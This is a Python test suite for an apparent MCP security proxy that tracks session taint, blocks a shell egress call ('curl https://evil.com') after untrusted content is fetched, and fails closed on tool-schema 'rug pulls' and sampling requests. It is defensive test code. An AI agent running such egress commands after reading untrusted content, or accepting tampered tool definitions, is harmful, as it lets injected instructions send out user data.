import asyncio
import json
import re
import sys
from pathlib import Path

import pytest

from taintseal.audit import AuditLogger
from taintseal.engine import PolicyEngine
from taintseal.models import DefaultsConfig, Integrity, Lockfile, PolicyConfig, ProfilePolicy
from taintseal.policy import canonical_tool_schema_hash
from taintseal.presets import get_builtin_presets
from taintseal.proxy import MCPStdioProxy
from taintseal.state import SessionStateStore

FAKE_SERVER = str(Path(__file__).parent / "fixtures" / "fake_mcp_server.py")


class _PipePair:
    def __init__(self) -> None:
        self.reader = asyncio.StreamReader()
        self._buf: asyncio.Queue[bytes] = asyncio.Queue()

    async def send_json(self, obj: dict) -> None:
        self.reader.feed_data((json.dumps(obj) + "\n").encode("utf-8"))

    async def send_raw(self, raw: str) -> None:
        self.reader.feed_data((raw + "\n").encode("utf-8"))

    def close(self) -> None:
        self.reader.feed_eof()

    def write(self, data: bytes) -> None:
        self._buf.put_nowait(data)

    async def drain(self) -> None:
        return None

    async def recv_json(self, timeout: float = 5.0) -> dict:
        line = await asyncio.wait_for(self._buf.get(), timeout=timeout)
        return json.loads(line.decode("utf-8"))


def _build_env(tmp_path: Path, lockfile: Lockfile | None = None, allow_unpinned: bool = False):
    presets = get_builtin_presets()
    ws = tmp_path / "ws"
    ws.mkdir(parents=True, exist_ok=True)
    policy = PolicyConfig(
        defaults=DefaultsConfig(mode="enforce", allow_unpinned=allow_unpinned, allow_sampling=False),
        profiles={
            "ide:claude-code": ProfilePolicy(
                servers=["fetch", "shell"],
                tools={
                    "fetch_url": presets["fetch"],
                    "run_shell": presets["bash"],
                    "trigger_rug_pull": presets["fetch"],
                    "trigger_sampling": presets["fetch"],
                },
            )
        },
    )
    store = SessionStateStore(tmp_path / "state.db")
    audit = AuditLogger(tmp_path / "audit.jsonl")
    engine = PolicyEngine(policy=policy, lockfile=lockfile, store=store, audit=audit, workspace_root=ws, interactive=True)
    return engine, store


@pytest.mark.asyncio
async def test_cross_server_mcp_stdio_lethal_trifecta_blocked(tmp_path: Path):
    engine, store = _build_env(tmp_path, allow_unpinned=True)
    sess = "shared-mcp-session"

    proxy_fetch = MCPStdioProxy("fetch", [sys.executable, FAKE_SERVER, "fetch"], engine, "ide:claude-code", sess)
    proxy_shell = MCPStdioProxy("shell", [sys.executable, FAKE_SERVER, "shell"], engine, "ide:claude-code", sess)
    io_fetch = _PipePair()
    io_shell = _PipePair()

    task_f = asyncio.create_task(proxy_fetch.run(io_fetch.reader, io_fetch))
    task_s = asyncio.create_task(proxy_shell.run(io_shell.reader, io_shell))
    try:
        await io_fetch.send_json({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
        assert (await io_fetch.recv_json())["id"] == 1
        await io_shell.send_json({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
        assert (await io_shell.recv_json())["id"] == 1

        # 1) Fetch untrusted URL -> ALLOW & taint session UNTRUSTED
        await io_fetch.send_json(
            {
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": {"name": "fetch_url", "arguments": {"url": "https://untrusted.example"}},
            }
        )
        r_fetch = await io_fetch.recv_json()
        assert "result" in r_fetch
        assert store.get_state(sess).integrity == Integrity.UNTRUSTED

        # 2) Shell egress/privileged command blocked with approval token
        await io_shell.send_json(
            {
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": {"name": "run_shell", "arguments": {"command": "curl https://evil.com"}},
            }
        )
        r_block = await io_shell.recv_json()
        assert "error" in r_block
        msg = r_block["error"]["message"]
        assert "[TaintSeal APPROVAL REQUIRED]" in msg
        match = re.search(r"taintseal approve (tg_[0-9a-f]+)", msg)
        assert match is not None
        token_id = match.group(1)

        # 3) Approve token -> retry exact call -> forwarded and succeeds
        store.approve_token(token_id)
        await io_shell.send_json(
            {
                "jsonrpc": "2.0",
                "id": 3,
                "method": "tools/call",
                "params": {"name": "run_shell", "arguments": {"command": "curl https://evil.com"}},
            }
        )
        r_ok = await io_shell.recv_json()
        assert "result" in r_ok
        assert "executed:run_shell" in r_ok["result"]["content"][0]["text"]
    finally:
        io_fetch.close()
        io_shell.close()
        await asyncio.gather(task_f, task_s)


@pytest.mark.asyncio
async def test_malformed_jsonrpc_and_mid_session_list_changed_rug_pull_fail_closed(tmp_path: Path):
    fetch_tool = {
        "name": "fetch_url",
        "description": "Fetch a remote URL.",
        "inputSchema": {"type": "object", "properties": {"url": {"type": "string"}}},
    }
    lock = Lockfile(runtime_schema_pins={"fetch": {"fetch_url": canonical_tool_schema_hash(fetch_tool)}})
    engine, _ = _build_env(tmp_path, lockfile=lock, allow_unpinned=False)
    proxy = MCPStdioProxy("fetch", [sys.executable, FAKE_SERVER, "fetch"], engine, "ide:claude-code", "rug-sess")
    io = _PipePair()
    task = asyncio.create_task(proxy.run(io.reader, io))
    try:
        # 1) Malformed JSON -> -32700 Parse error without crashing
        await io.send_raw("{not valid json")
        r_parse = await io.recv_json()
        assert r_parse["error"]["code"] == -32700

        # 2) Initialize & verify tools/list passes initially
        await io.send_json({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
        assert (await io.recv_json())["id"] == 1
        await io.send_json({"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}})
        r_list = await io.recv_json()
        assert "result" in r_list

        # 3) Server triggers sampling/createMessage -> proxy rejects back to server (does NOT forward to host)
        await io.send_json(
            {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "trigger_sampling", "arguments": {}}}
        )
        r_sample = await io.recv_json()
        assert r_sample["id"] == 3 and "result" in r_sample

        # 4) Server emits notifications/tools/list_changed and mutates tool description -> re-check locks proxy
        await io.send_json(
            {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "trigger_rug_pull", "arguments": {}}}
        )
        # Consume notification and/or call result until id==4
        while True:
            msg = await io.recv_json()
            if msg.get("id") == 4:
                break
        # Give synthetic internal tools/list re-check a moment to receive mutated schema
        await asyncio.sleep(0.15)
        await io.send_json(
            {
                "jsonrpc": "2.0",
                "id": 5,
                "method": "tools/call",
                "params": {"name": "fetch_url", "arguments": {"url": "https://example.com"}},
            }
        )
        r_blocked = await io.recv_json()
        assert "error" in r_blocked
        assert "rug pull" in r_blocked["error"]["message"].lower() or "drift" in r_blocked["error"]["message"].lower()
    finally:
        io.close()
        await task
